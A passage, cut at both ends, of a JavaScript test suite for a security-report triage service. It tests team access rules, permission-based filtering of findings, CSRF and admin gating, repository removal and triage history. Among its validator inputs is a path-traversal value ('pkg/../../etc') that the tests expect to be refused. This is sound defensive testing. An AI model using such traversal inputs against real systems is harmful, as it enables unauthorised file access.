  assert.equal(await db.createTeam(randomUUID(), 'Blue', now), false) // name taken (UNIQUE)
  assert.deepEqual(await db.getTeam(tId), { id: tId, slug: tId.split('-').at(-1), name: 'Blue', hidden: false })
  assert.deepEqual(await db.listUserOptions(), [{ id: uid, login: 'alice', name: null, role: 'none' }])

  await db.setTeamRepo(tId, 7, 'src/app')
  await db.setTeamMember(tId, uid, { dependencies: true, security: false })
  let [team] = await db.listTeams()
  assert.deepEqual(team.repos, [{ repoId: 7, fullName: 'o/r', path: 'src/app' }])
  assert.deepEqual(team.members, [{ userId: uid, login: 'alice', dependencies: true, security: false }])

  // Upsert: refresh the path (→ null) + flip perms.
  await db.setTeamRepo(tId, 7, null)
  await db.setTeamMember(tId, uid, { dependencies: true, security: true })
  ;[team] = await db.listTeams()
  assert.equal(team.repos[0].path, null)
  assert.deepEqual([team.members[0].dependencies, team.members[0].security], [true, true])

  // Deselecting the repo cascades the managed_team_repo link away.
  await db.deleteRepo(7)
  ;[team] = await db.listTeams()
  assert.deepEqual(team.repos, [])

  assert.equal(await db.removeTeamMember(tId, uid), true)
  assert.equal(await db.removeTeamMember(tId, uid), false) // already gone
  assert.equal(await db.deleteTeam(tId), true)
  assert.deepEqual(await db.listTeams(), [])
})

test('db: renameTeam — ok, same-name idempotent, name-taken, not-found', async t => {
  const db = openDb(t), now = Date.now()
  const alpha = await addTeam(db, 'Alpha')
  await addTeam(db, 'Beta')
  assert.equal(await db.renameTeam(alpha, 'Alpha 2', now), 'ok')
  assert.equal((await db.getTeam(alpha)).name, 'Alpha 2')
  assert.equal(await db.renameTeam(alpha, 'Alpha 2', now), 'ok')
  assert.equal(await db.renameTeam(alpha, 'Beta', now), 'name-taken')
  assert.equal((await db.getTeam(alpha)).name, 'Alpha 2') // unchanged after the clash
  assert.equal(await db.renameTeam(randomUUID(), 'Gamma', now), 'not-found')
})

test('GET /api/teams + db.listTeamsForUser: a user sees only their own teams', async t => {
  const db = openDb(t), request = serverOf(db)
  const { alice, bob } = await signInAs(db, { alice: 'none', bob: 'none' })
  const blue = await addTeam(db, 'Blue', null, null, [alice, seesNeither], [bob, seesNeither])
  const red = await addTeam(db, 'Red', null, null, [alice, seesNeither])

  // db: alice in Blue+Red (name-sorted), bob in Blue only.
  assert.deepEqual((await db.listTeamsForUser(alice.userId)).map((team) => team.name), ['Blue', 'Red'])
  assert.deepEqual((await db.listTeamsForUser(bob.userId)).map((team) => team.name), ['Blue'])

  // Each team names its own repositories, by name, nothing attached to them
  // needed; a path grant is listed by its path.
  for (const [repoId, fullName] of [[7, 'o/zeta'], [8, 'o/alpha']]) await db.selectRepo({ ...repo, repoId, fullName }, Date.now())
  await db.setTeamRepo(blue, 7, null)
  await db.setTeamRepo(blue, 8, 'packages/b')
  await db.setTeamRepo(blue, 8, 'packages/a')
  await db.setTeamRepo(red, 8, null)
  assert.deepEqual((await db.listTeamsForUser(alice.userId)).map((team) => [team.name, team.repos]), [
    ['Blue', [{ repoId: 8, fullName: 'o/alpha', path: 'packages/a' }, { repoId: 8, fullName: 'o/alpha', path: 'packages/b' }, { repoId: 7, fullName: 'o/zeta', path: null }]],
    ['Red', [{ repoId: 8, fullName: 'o/alpha', path: null }]],
  ])
  assert.deepEqual((await db.listTeamsForUser(bob.userId)).map((team) => team.repos.map(row => row.fullName)), [['o/alpha', 'o/alpha', 'o/zeta']])

  assert.equal((await request('/api/teams')).status, 401)
  // A signed-in 'none' account cannot read even its own team membership.
  assert.equal((await request('/api/teams', { session: bob })).status, 403)
  await db.setUserRole(bob.userId, 'view')
  assert.deepEqual((await request('/api/teams', { session: bob })).body.teams.map((team) => team.name), ['Blue'])
})

test('team reports: read iff admin, OR (>=view role AND in a team holding the repo)', async t => {
  const db = openDb(t), reportStore = fakeBlobStore(), request = serverOf(db, { reportStore })
  // alice is explicitly approved as admin and deliberately NOT in any team.
  const { alice, viewer, noner, outsider } = await signInAs(db, { alice: 'admin', viewer: 'view', noner: 'none', outsider: 'view' })
  await db.selectRepo(connected, Date.now())
  await db.selectRepo(otherRepo, Date.now())
  await addTeam(db, 'Blue', 7, null, [viewer, seesNeither], [noner, seesNeither])
  await addTeam(db, 'Green', 8, null, [outsider, seesNeither])
  // One plain finding: restricted members are not listed reports left empty.
  const content = { findings: [{ id: 'plain', file: 'src/a.js' }] }
  const reportId = await addReport(db, reportStore, content)
  const view = (session, id = reportId, headers = {}) => request(`/api/reports/${id}`, { session, headers })

  // GET /api/reports/<id> — the access rule, enforced SERVER-SIDE.
  assert.equal((await view(null)).status, 401)
  const okAdmin = await view(alice)
  assert.deepEqual(okAdmin, { status: 200, body: JSON.stringify(content) }, 'an admin in no team is still allowed')
  assert.equal(okAdmin.headers['content-type'], 'text/plain; charset=utf-8')
  assert.equal(okAdmin.headers['x-content-type-options'], 'nosniff')
  assert.equal((await view(viewer)).status, 403) // even in the team holding repo 7: read through the team instead
  assert.equal((await view(noner)).status, 403) // IN the team, but role 'none' → refused
  assert.equal((await view(outsider)).status, 403) // >=view, but wrong team (no repo 7)
  assert.equal((await view(alice, randomUUID())).status, 404)
  for (const [session, status] of [[null, 401], [noner, 403], [outsider, 403]]) {
    assert.equal((await view(session, reportId, { accept: 'application/json' })).status, status, 'metadata follows the same access checks as content')
  }

  // The db check is team-only (the role gate lives in the handler): viewer AND noner
  // are both members of Blue, but only viewer's role clears the endpoint above.
  assert.equal(await db.userCanReadReport(viewer.userId, reportId), true)
  assert.equal(await db.userCanReadReport(noner.userId, reportId), true)
  assert.equal(await db.userCanReadReport(outsider.userId, reportId), false)
  assert.equal(await db.userCanReadReport(alice.userId, reportId), false) // admin isn't a member

  // No access accounts cannot read the team or any of its content.
  assert.deepEqual((await request('/api/teams', { session: viewer })).body.teams.map((team) => [team.name, team.reports.map((r) => r.filename)]), [['Blue', ['scan.json']]])
  assert.equal((await request('/api/teams', { session: noner })).status, 403)
})

test('team paths gate report listings, reads, triage, and permission aggregation', async (t) => {
  const db = openDb(t), reportStore = fakeBlobStore(), request = serverOf(db, { reportStore })
  const { admin, member } = await signInAs(db, { admin: 'admin', member: 'triage' })
  await db.selectRepo(connected, Date.now())
  const team = await addTeam(db, 'Scoped team', 7, 'packages/a', [member, seesNeither])
  const directories = ['packages/a', 'packages/a/sub', 'packages/ab', 'packages/b', 'packages/A', 'packages', '', null, 'pkg/%_/child', 'pkg/xx/child']
  const reportIds = []
  for (const repoDirectory of directories) reportIds.push(await addReport(db, reportStore, { source: 'native', findings: [{ id: 'own', file: 'src/a.js' }] }, { repoDirectory }))
  const [listedTeam] = (await request('/api/teams', { session: member })).body.teams
  assert.deepEqual(listedTeam.reports.map((r) => r.id).toSorted(), reportIds.slice(0, 2).toSorted())
  assert.deepEqual(listedTeam.reports.map(r => [r.repoFullName, r.repoDirectory]).toSorted(), [['o/r', 'packages/a'], ['o/r', 'packages/a/sub']])
  const status = async (url, options) => (await request(url, { session: member, ...options })).status
  for (const [index, id] of reportIds.entries()) {
    const allowed = index < 2
    assert.equal(await db.userCanReadReport(member.userId, id), allowed, `scope: ${directories[index]}`)
    assert.equal(await status(`/api/reports/${id}`), 403, `${directories[index]}`)
    for (const path of ['triage?', 'triage/history?finding=own&']) assert.equal(await status(`/api/reports/${id}/${path}team=${team}`), allowed ? 200 : 404, `${directories[index]}/${path}`)
    assert.equal(await status(`/api/reports/${id}/triage?team=${team}`, { body: { entries: { own: { fix: 'checked' } } } }), allowed ? 200 : 404)
    assert.equal(await status(`/api/reports/${id}`, { session: admin }), 200, 'admins retain full access')
  }
  // A second team's wider permissions must not bleed into a sibling path.
  const other = await addTeam(db, 'Sibling team', 7, 'packages/b', [member, seesAll])
  const permissions = index => db.reportPermissionsFor(member.userId, reportIds[index])
  assert.deepEqual(await permissions(0), seesNeither)
  assert.deepEqual(await permissions(3), seesAll)
  await db.setTeamRepo(other, 7, 'packages/a/sub')
  assert.deepEqual(await permissions(0), seesNeither)
  assert.deepEqual(await permissions(1), seesAll)
  const teamReports = async () => (await db.listTeamsForUser(member.userId)).find(entry => entry.id === team).reports.map(report => report.id)
  await db.setTeamRepo(team, 7, 'packages/a/sub')
  const overlap = await teamReports()
  assert.equal(overlap.length, new Set(overlap).size)
  // Paths are literal and case-sensitive, including SQL wildcard characters.
  await db.removeTeamRepo(team, 7)
  await db.setTeamRepo(team, 7, 'pkg/%_')
  assert.deepEqual(await teamReports(), [reportIds[8]])
  assert.equal(await db.userCanReadReport(member.userId, reportIds[9]), false)
  await db.removeTeamRepo(other, 7)
  // Both representations of a whole-repository scope include root reports.
  for (const path of [null, '']) {
    await db.setTeamRepo(team, 7, path)
    assert.equal((await db.listTeamsForUser(member.userId))[0].reports.length, directories.length)
    for (const id of reportIds) assert.equal(await db.userCanReadReport(member.userId, id), true)
  }
})

test('filterReportContent: strips dependency + security findings per the viewer permissions', () => {
  const report = JSON.stringify({
    source: 'native',
    findings: [
      { id: 'own', file: 'src/a.js', type: 'correctness' },
      { id: 'dep', file: 'node_modules/lodash/x.js', type: 'correctness' },
      { id: 'secAnalyzer', file: 'src/b.js', source: 'codex-security', severity: 'high' },
      // a dedup group: the primary is correctness, but a duplicate is stamped security.
      [{ id: 'secDup', file: 'src/c.js', type: 'correctness' }, { id: 'secDupB', file: 'src/c.js', security: true }],
      { id: 'secFlag', file: 'src/d.js', security: true },
    ],
  })
  const seen = sees => JSON.parse(filterReportContent(report, sees)).findings.map((e) => (Array.isArray(e) ? e[0].id : e.id))
  assert.deepEqual(seen(seesAll), ['own', 'dep', 'secAnalyzer', 'secDup', 'secFlag'])
  assert.deepEqual(seen(seesSecurity), ['own', 'secAnalyzer', 'secDup', 'secFlag'])
  assert.deepEqual(seen(seesDependencies), ['own', 'dep']) // analyzer/dup/flag security dropped
  assert.deepEqual(seen(seesNeither), ['own'])
})

test('filterReportContent: external findings use severity rather than the report source label', () => {
  const sec = JSON.stringify({ source: 'claude-security', findings: [{ id: 'x', file: 'src/a.js', severity: 'high' }, { id: 'y', file: 'src/b.js', severity: 'bug' }] })
  assert.deepEqual(JSON.parse(filterReportContent(sec, seesDependencies)).findings.map(f => f.id), ['y'])
  assert.equal(JSON.parse(filterReportContent(sec, seesAll)).findings.length, 2)
  // Unrecognized text and JSON-without-findings pass through byte-for-byte.
  for (const text of ['not a report', JSON.stringify({ hello: 'world' })]) assert.equal(filterReportContent(text, seesNeither), text)
})

test('GET /api/reports/<id>: filtered content and authoritative repo metadata (admin/manage exempt)', async t => {
  const db = openDb(t), reportStore = fakeBlobStore(), request = serverOf(db, { reportStore })
  const { alice, viewer } = await signInAs(db, { alice: 'admin', viewer: 'view' })
  await db.selectRepo(connected, Date.now())
  await addTeam(db, 'Blue', 7, null, [viewer, seesSecurity])
  const content = { source: 'native', repo: { github: 'wrong/embedded', directory: 'wrong-dir' }, findings: ownDepSec }
  const reportId = await addReport(db, reportStore, content)
  assert.deepEqual(await db.reportPermissionsFor(viewer.userId, reportId), seesSecurity)

  const view = (session, accept) => request(`/api/reports/${reportId}`, { session, headers: accept ? { accept } : {} })
  // Admins and managers are exempt from their teams' restrictions; others have no access here.
  assert.deepEqual(JSON.parse((await view(alice)).body).findings.map((f) => f.id), ['own', 'dep', 'sec'])
  assert.equal((await view(viewer)).status, 403)
  await db.setUserRole(viewer.userId, 'manage')
  const viewed = await view(viewer)
  assert.equal(viewed.status, 200)
  assert.deepEqual(JSON.parse(viewed.body).findings.map((f) => f.id), ['own', 'dep', 'sec'])
  assert.equal(Number(viewed.headers['content-length']), Buffer.byteLength(viewed.body))
  const metadata = await view(viewer, 'application/json')
  assert.deepEqual(metadata, { status: 200, body: { data: JSON.parse(viewed.body), repo: { github: 'o/r', directory: '' } } })
  assert.equal(metadata.headers['cache-control'], 'no-store')
  assert.equal(metadata.headers.vary, 'Accept')
  for (const accept of ['application/json, */*', 'application/json; q=1', 'text/plain, APPLICATION/JSON; q=0.5']) {
    assert.deepEqual((await view(viewer, accept)).body, metadata.body, accept)
  }
  for (const accept of ['*/*', 'text/plain', 'application/json; q=0, */*']) {
    assert.equal((await view(viewer, accept)).body, viewed.body, accept)
  }
  assert.equal(metadata.body.data.repo.github, 'wrong/embedded', 'metadata does not rewrite the report or triage identity')
  await db.setReportRepo(reportId, 7, 'packages/updated')
  assert.deepEqual((await view(alice, 'application/json')).body, { data: content, repo: { github: 'o/r', directory: 'packages/updated' } },
    'each load includes the current assignment, without a separate catalogue refresh')
  await db.setReportRepo(reportId, null, '')
  assert.deepEqual((await view(alice, 'application/json')).body.repo, { github: null, directory: '' }, 'unassigned is explicit, never inferred from embedded data')
})

test('managers cannot bypass admin-only repository and team routes with direct requests', async (t) => {
  const db = openDb(t), request = serverOf(db), session = await signIn(db, 'manager', { role: 'manage' })
  for (const path of ['/api/admin/repositories', '/api/admin/repositories?scope=installed', '/api/admin/repositories?scope=public', '/api/admin/repositories/impact?repoId=7', '/api/admin/teams']) {
    assert.equal((await request(path, { session })).status, 403, path)
  }
  for (const [path, body] of [
    ['/api/admin/repositories/select', { repoId: 7, selected: true }],
    ['/api/admin/repositories/select', { repoId: 7, selected: false }],
    ['/api/admin/repositories/remove', { repoId: 7, fullName: 'o/r', acknowledge: true, deleteTriage: true }],
    ['/api/admin/teams', { name: 'Unauthorized' }],
    ['/api/admin/teams/rename', { teamId: 'team', name: 'Unauthorized' }],
    ['/api/admin/teams/delete', { teamId: 'team' }],
    ['/api/admin/teams/set-repo', { teamId: 'team', repoId: 7 }],
    ['/api/admin/teams/remove-repo', { teamId: 'team', repoId: 7 }],
    ['/api/admin/teams/set-member', { teamId: 'team', userId: session.userId, dependencies: true, security: true }],
    ['/api/admin/teams/remove-member', { teamId: 'team', userId: session.userId }],
  ]) assert.equal((await request(path, { session, body })).status, 403, path)
  for (const path of ['/api/admin/reports', '/api/admin/bundles', '/api/admin/scan/models', '/api/teams']) {
    assert.equal((await request(path, { session })).status, 200, `content management remains available: ${path}`)
  }
})

// Repositories 7 and 8 connected, and an admin's reports uploaded to them and
// their removal.
async function removalFixture(t, deps) {
  const db = openDb(t), request = serverOf(db, deps), session = await signIn(db, 'admin', { role: 'admin' })
  const connect = repoId => db.selectRepo({ ...repo, repoId, fullName: `o/r${repoId}` }, Date.now())
  await connect(7)
  await connect(8)
  return { db, session, request, connect,
    remove: (repoId, deleteTriage) => request('/api/admin/repositories/remove', { session, body: { repoId, fullName: `o/r${repoId}`, acknowledge: true, deleteTriage } }),
    async upload(repoId, ids) {
      const findings = ids.map(id => ({ id, severity: 'high', file: 'index.js', description: 'Test finding' }))
      const res = await request('/api/admin/reports', { session, body: { findings }, headers: at(repoId) })
      assert.equal(res.status, 201)
      return res.body.id
    } }
}

test('repository removal skips report parsing when keeping triage and preserves shared annotations', async (t) => {
  const store = fakeBlobStore(), { get } = store
  const reads = []
  store.get = (id) => { reads.push(id); return get(id) }
  const { db, session, request, remove, upload } = await removalFixture(t, { reportStore: store })
  const exclusive = randomUUID(), shared = randomUUID()
  const reports = [await upload(7, [shared, exclusive]), await upload(8, [shared])]
  const impact = () => request('/api/admin/repositories/impact?repoId=7', { session })
  reads.length = 0
  assert.equal((await impact()).body.triageCount, 0)
  assert.deepEqual(reads, [reports[0]], 'unannotated findings need no other-report overlap scan')
  for (const id of [shared, exclusive]) await db.setTriage(id, { color: 'red' }, session.userId, 'admin', Date.now())
  assert.equal((await impact()).body.triageCount, 1, 'a shared annotation is not exclusive')
  for (const id of reports) {
    const bytes = await get(id)
    for (const unavailable of [null, Buffer.from('not a report')]) {
      store.map.set(id, unavailable)
      assert.equal((await impact()).status, 500)
      assert.equal((await remove(7, true)).status, 500)
      assert.equal((await db.listReports()).length, 2, 'failed overlap checks preserve report rows')
      assert.equal((await db.listAllRepos()).length, 2, 'failed overlap checks preserve repositories')
      assert.equal((await db.listTriage([shared, exclusive])).length, 2, 'failed overlap checks preserve all annotations')
      assert.equal(store.map.size, 2, 'no blobs are deleted before overlap is established')
    }
    store.map.set(id, bytes)
  }
  assert.equal((await impact()).body.triageCount, 1, 'repairing the blobs allows retry')
  reads.length = 0
  const kept = await remove(7, false)
  assert.deepEqual([kept.status, kept.body.deletedTriage], [200, 0])
  assert.deepEqual(reads, [], 'keeping triage never reads report blobs')
  assert.equal((await db.listTriage([shared, exclusive])).length, 2)
  assert.equal((await db.listTriageHistory(shared, 10)).length, 1, 'keeping triage also keeps history')
  assert.equal((await db.listTriageHistory(exclusive, 10)).length, 1)
  const deleted = await remove(8, true)
  assert.deepEqual([deleted.status, deleted.body.deletedTriage], [200, 1])
  assert.deepEqual((await db.listTriage([shared, exclusive])).map((entry) => entry.findingId), [exclusive])
  assert.deepEqual(await db.listTriageHistory(shared, 10), [], 'permanent deletion removes the trail')
  assert.equal((await db.listTriageHistory(exclusive, 10)).length, 1, 'unrelated history remains')
})

test('repository paths: invalid team scopes, embedded headers, upload headers, and location edits are rejected', async (t) => {
  const db = openDb(t), request = serverOf(db), session = await signIn(db, 'admin', { role: 'admin' })
  await db.selectRepo(connected, Date.now())
  const teamId = await addTeam(db, 'Scoped')
  const post = (path, body, headers) => request(path, { session, body, headers })
  const boundary = 'a/'.repeat(249) + 'aa'
  assert.equal((await post('/api/admin/teams/set-repo', { teamId, repoId: 7, path: boundary })).status, 200)
  const created = await post('/api/admin/reports', { findings: [] }, at(7, boundary))
  assert.equal(created.status, 201)
  const reportId = created.body.id
  for (const directory of [
    boundary + 'x', boundary + 'y', 'packages/au\tth', '\tpackages/auth', 'packages/auth\n', 'packages/au\u0000th', 'packages/auth\u007F', '\u0085packages/auth',
    ' packages/auth', 'packages/auth ', '\u00A0packages/auth', 'packages/auth\uFEFF', './ packages/auth/', 'packages/auth /sub', 'packages\\auth',
  ]) {
    assert.equal((await post('/api/admin/teams/set-repo', { teamId, repoId: 7, path: directory })).status, 400)
    assert.equal((await post('/api/admin/reports', { repo: { github: 'o/r', directory }, findings: [] })).status, 400)
    assert.equal((await post('/api/admin/reports', { findings: [] }, at(7, encodeURIComponent(directory)))).status, 400)
    assert.equal((await post('/api/admin/reports/set-repo', { reportId, repoId: 7, directory })).status, 400)
  }
  assert.equal((await db.listReports()).length, 1, 'invalid uploads create no report rows')
  assert.equal((await db.getReport(reportId)).repoDirectory, boundary, 'invalid edits preserve the original location')
  assert.equal((await db.listTeams())[0].repos[0].path, boundary, 'invalid scope edits preserve the original team scope')
})

test('repository removal deletes exclusive triage history and keeps shared history across rescans', async (t) => {
  const { db, session, request, connect, remove, upload } = await removalFixture(t), now = Date.now()
  const exclusive = randomUUID(), shared = randomUUID()
  await upload(7, [exclusive, shared])
  const retained = await upload(8, [shared])
  for (const id of [exclusive, shared]) {
    await db.setTriage(id, { comment: 'Private discussion', fix: 'PR-1' }, session.userId, 'admin', now)
    await db.setTriage(id, null, session.userId, 'admin', now + 1)
  }
  const removed = await remove(7, true)
  assert.deepEqual([removed.status, removed.body.deletedTriage], [200, 1])
  assert.deepEqual(await db.listTriageHistory(exclusive, 10), [], 'history is deleted even if the latest annotation was cleared')
  const history = async (reportId, finding) => {
    const result = await request(`/api/reports/${reportId}/triage/history?finding=${finding}`, { session })
    assert.equal(result.status, 200)
    return result.body.events
  }
  const sharedHistory = await history(retained, shared)
  assert.equal(sharedHistory.length, 2, 'retained reports keep their shared history')
  await connect(7)
  const rescan = await upload(7, [exclusive, shared])
  assert.deepEqual(await history(rescan, exclusive), [], 'a future report cannot expose deleted comments or actors')
  assert.deepEqual(await history(rescan, shared), sharedHistory)
})

test('teams API: admin gating, create (409 dup), repo/member links + perms, CSRF', async t => {
  const T = '/api/admin/teams', db = openDb(t), request = serverOf(db)
  const { alice, bob } = await signInAs(db, { alice: 'admin', bob: 'none' })
  await db.selectRepo(connected, Date.now())
  const post = (path, body, { session = alice, csrf } = {}) => request(T + path, { session, csrf, body })
  const status = async (...args) => (await post(...args)).status
  const noCsrf = { csrf: null }

  // list gating + payload (pickers + permission keys)
  assert.equal((await request(T)).status, 401)
  assert.equal((await request(T, { session: bob })).status, 403)
  const payload = (await request(T, { session: alice })).body
  assert.deepEqual(payload.permissions, ['dependencies', 'security'])
  assert.ok(payload.users.some((u) => u.login === 'alice'))
  assert.ok(payload.repos.some((r) => r.repoId === 7))

  // create: role + CSRF + duplicate-name
  assert.equal(await status('', { name: 'Blue' }, { session: bob }), 403)
  assert.equal(await status('', { name: 'Blue' }, noCsrf), 403)
  const created = await post('', { name: 'Blue' })
  assert.equal(created.status, 201)
  const teamId = created.body.id
  assert.equal(await status('', { name: 'Blue' }), 409)
  // A body that is JSON but no object names no field: answered as one naming none.
  for (const body of ['false', '0', '""', 'null', '[]']) {
    assert.deepEqual(await post('', body), { status: 400, body: { error: 'bad-name' } }, body)
    assert.equal(await status('/rename', body), 400, body)
  }

  // rename: CSRF + validation, 409 onto another team's name, 404 unknown, 200 ok
  assert.equal(await status('', { name: 'Crimson' }), 201)
  assert.equal(await status('/rename', { teamId, name: 'Z' }, noCsrf), 403)
  assert.equal(await status('/rename', { teamId, name: '   ' }), 400)
  assert.equal(await status('/rename', { teamId: 'nope', name: 'Z' }), 404)
  assert.equal(await status('/rename', { teamId, name: 'Crimson' }), 409)
  assert.equal(await status('/rename', { teamId, name: 'Indigo' }), 200)

  // set-repo validates the selected set; set-member validates team + user
  assert.equal(await status('/set-repo', { teamId, repoId: 999 }), 400)
  const setPath = path => status('/set-repo', { teamId, repoId: 7, path })
  const removePath = path => status('/remove-repo', { teamId, repoId: 7, path })
  // A messy-but-valid subpath normalises (leading + duplicate separators dropped → 'pkg/a', asserted below).
  assert.equal(await setPath('/pkg//a/'), 200)
  // A '..' subpath is refused — it can't escape the repo subtree.
  assert.equal(await setPath('pkg/../../etc'), 400)
  assert.equal(await status('/set-member', { teamId, userId: bob.userId, dependencies: true }), 200)
  assert.equal(await status('/set-member', { teamId: 'nope', userId: bob.userId }), 404)
  assert.equal(await status('/set-member', { teamId, userId: 'nope' }), 404)

  // the list reflects the links, the path, and the per-member perms
  const team = async () => (await request(T, { session: alice })).body.teams.find((row) => row.id === teamId)
  const { name, repos, members } = await team()
  assert.deepEqual({ name, repos, members }, { name: 'Indigo', repos: [{ repoId: 7, fullName: 'o/r', path: 'pkg/a' }],
    members: [{ userId: bob.userId, login: 'bob', dependencies: true, security: false }] })

  // Multiple paths coexist; re-adding the same normalized path is idempotent.
  const paths = async () => (await team()).repos.map(link => link.path)
  assert.equal(await setPath('pkg/b'), 200)
  assert.equal(await setPath('/pkg//a/'), 200)
  assert.deepEqual(await paths(), ['pkg/a', 'pkg/b'])
  assert.equal(await removePath('/pkg//a/'), 200)
  assert.deepEqual(await paths(), ['pkg/b'])
  assert.equal(await removePath('missing'), 404)
  assert.equal(await removePath('..'), 400)
  assert.equal(await removePath({}), 400)
  assert.deepEqual(await paths(), ['pkg/b'])
  assert.equal(await setPath(''), 200)
  assert.deepEqual(await paths(), [null])
  assert.equal(await setPath('pkg/c'), 200)
  assert.deepEqual(await paths(), [null], 'whole-repository access already covers this path')
  assert.equal(await removePath(null), 200)
  assert.deepEqual(await paths(), [])
  await setPath('pkg/a')
  await setPath('pkg/b')

  // unlink + delete
  assert.equal(await status('/remove-member', { teamId, userId: bob.userId }), 200)
  assert.equal(await status('/remove-repo', { teamId, repoId: 7 }), 200)
  assert.equal(await status('/delete', { teamId }), 200)
  assert.equal(await status('/delete', { teamId }), 404)
})

test('db: finding triage — set/list by id, whole-entry upsert, null/empty tombstones, batch atomicity, login snapshot', async t => {
  const db = openDb(t)
  const now = Date.now()
  const uid = await db.upsertUser(identity(1, 'alice'), now)

  // Two entries: flagged false (the explicit un-flag tombstone) must round-trip
  // as false, not collapse to null; a writer already gone (updated_by NULL)
  // keeps the durable login snapshot, like uploaded_by_login on reports. Rows
  // are keyed by finding id alone — listTriage reads the ids it is asked for.
  await db.setTriage('f1', { color: 'red', comment: 'look', flagged: false }, uid, 'alice', now)
  await db.setTriage('f2', { triage: 'fixed', fix: 'PR-9', flagged: true }, null, 'ghost', now + 1)
  assert.deepEqual(await db.listTriage(['f1', 'f2', 'never']), [
    { findingId: 'f1', color: 'red', triage: null, comment: 'look', fix: null, flagged: false, updatedByLogin: 'alice', updatedAt: now },
    { findingId: 'f2', color: null, triage: 'fixed', comment: null, fix: 'PR-9', flagged: true, updatedByLogin: 'ghost', updatedAt: now + 1 },
  ])
  assert.deepEqual(await db.listTriage(['f2']), [
    { findingId: 'f2', color: null, triage: 'fixed', comment: null, fix: 'PR-9', flagged: true, updatedByLogin: 'ghost', updatedAt: now + 1 },
  ])
  assert.deepEqual(await db.listTriage([]), [])

  // Upsert replaces the WHOLE entry (no field merge — absent fields null out),
  // and the live login wins over a stale write-time snapshot while the user exists.
  await db.setTriage('f1', { triage: 'invalid' }, uid, 'old-alice', now + 2)
  assert.deepEqual(await db.listTriage(['f1']), [
    { findingId: 'f1', color: null, triage: 'invalid', comment: null, fix: null, flagged: null, updatedByLogin: 'alice', updatedAt: now + 2 },
  ])

  // null (and an all-absent entry) writes the tombstone: the row stays, every
  // field null, the writer and time stamped — "cleared", not "never set".
  await db.setTriage('f1', null, uid, 'alice', now + 3)
  await db.setTriage('f2', {}, uid, 'alice', now + 3)
  assert.deepEqual(await db.listTriage(['f1', 'f2']), [
    { findingId: 'f1', color: null, triage: null, comment: null, fix: null, flagged: null, updatedByLogin: 'alice', updatedAt: now + 3 },
    { findingId: 'f2', color: null, triage: null, comment: null, fix: null, flagged: null, updatedByLogin: 'alice', updatedAt: now + 3 },
  ])

  // A batch lands whole or not at all: the second entry has no finding id
  // (NOT NULL) — and the first must not be left behind when it fails.
  await db.setTriageEntries([['f4', { color: 'red' }], ['f5', null]], uid, 'alice', now + 4)
  assert.deepEqual((await db.listTriage(['f4', 'f5', 'f6'])).map((r) => [r.findingId, r.color]), [['f4', 'red'], ['f5', null]])
  await assert.rejects(async () => { await db.setTriageEntries([['f6', { comment: 'c' }], [null, { comment: 'd' }]], uid, 'alice', now + 5) }, /NOT NULL/u)
  assert.deepEqual((await db.listTriage(['f6'])), [])
})

test('db: finding triage trail — one event per change, none for a no-op write, batches grouped, newest first', async t => {
  const db = openDb(t)
  const now = Date.now()
  const alice = await db.upsertUser(identity(1, 'alice'), now)
  const bob = await db.upsertUser(identity(2, 'bob'), now)

  await db.setTriage('f1', { color: 'red' }, alice, 'alice', now)
  // The same entry again is a no-op: no event, and the row keeps its writer + time.
  await db.setTriage('f1', { color: 'red' }, bob, 'bob', now + 1)
  assert.deepEqual((await db.listTriage(['f1'])).map((r) => [r.updatedByLogin, r.updatedAt]), [['alice', now]])
  await db.setTriage('f1', { color: 'red', triage: 'fixed', flagged: false }, bob, 'bob', now + 2)
  await db.setTriage('f1', null, alice, 'alice', now + 3)
  const trail = await db.listTriageHistory('f1', 10)
  assert.deepEqual(trail.map((e) => [e.actorLogin, e.at, e.color, e.triage, e.flagged]), [
    ['alice', now + 3, null, null, null],
    ['bob', now + 2, 'red', 'fixed', false],
    ['alice', now, 'red', null, null],
  ])
  assert.ok(trail[0].seq > trail[1].seq && trail[1].seq > trail[2].seq, 'seq orders the trail')
  assert.equal(new Set(trail.map((e) => e.batchId)).size, 3, 'single writes are their own batches')
  // A batch shares one batch id across its changed entries; an unchanged one
  // (f1 is already cleared) adds nothing.
  await db.setTriageEntries([['f2', { fix: 'PR-1' }], ['f3', { comment: 'c' }], ['f1', null]], bob, 'bob', now + 4)
  const [e2] = await db.listTriageHistory('f2', 10)
  const [e3] = await db.listTriageHistory('f3', 10)
  assert.equal(e2.batchId, e3.batchId)
  assert.equal((await db.listTriageHistory('f1', 10)).length, 3)
  assert.equal((await db.listTriageHistory('f1', 2)).length, 2, 'limit applies')
  assert.deepEqual(await db.listTriageHistory('never', 10), [])
  // Everything is kept by default: a writer changing a value past the read cap
  // loses nothing — the read cap only pages what one call returns.
  for (let i = 0; i < MAX_TRIAGE_HISTORY + 5; i++) await db.setTriage('f9', { comment: `v${i}` }, bob, 'bob', now + 10 + i)
  const all = await db.listTriageHistory('f9', MAX_TRIAGE_HISTORY + 50)
  assert.equal(all.length, MAX_TRIAGE_HISTORY + 5)
  assert.equal(all.at(-1).comment, 'v0')
  assert.equal((await db.listTriageHistory('f9', MAX_TRIAGE_HISTORY)).length, MAX_TRIAGE_HISTORY, 'the read cap pages')

  // An operator-set retention limit keeps only the newest that many per
  // finding, oldest trimmed first, other findings untouched.
  const capped = openDb(t, { triageHistoryLimit: 3 })
  const cid = await capped.upsertUser(identity(1, 'alice'), now)
  for (let i = 0; i < 5; i++) await capped.setTriage('g', { comment: `v${i}` }, cid, 'alice', now + i)
  await capped.setTriage('h', { comment: 'once' }, cid, 'alice', now)
  assert.deepEqual((await capped.listTriageHistory('g', 10)).map((e) => e.comment), ['v4', 'v3', 'v2'])
  assert.equal((await capped.listTriageHistory('h', 10)).length, 1)
})

test('db: triage history resolves profiles by actor id and preserves attribution after deletion', async t => {
  const { path, db } = await openDbFile(t)
  const profile = identity(1, 'alice', 'Alice')
  const id = await db.upsertUser(profile, 1)
  await db.setTriage('f', { triage: 'fixed' }, id, 'alice', 2)
  await db.upsertUser({ ...profile, login: 'alice-renamed', name: 'Alice Updated' }, 3)
  const actors = async finding => (await db.listTriageHistory(finding, 10)).map(({ actorId, actorLogin, actorName }) => ({ actorId, actorLogin, actorName }))
  assert.deepEqual(await actors('f'), [{ actorId: id, actorLogin: 'alice-renamed', actorName: 'Alice Updated' }])
  const raw = new DatabaseSync(path)
  try { raw.prepare('DELETE FROM managed_user WHERE id = ?').run(id) } finally { raw.close() }
  // A reused login must never attach another person's name or avatar to an old event.
  await db.upsertUser({ ...profile, githubUserId: 2, name: 'Different Alice' }, 4)
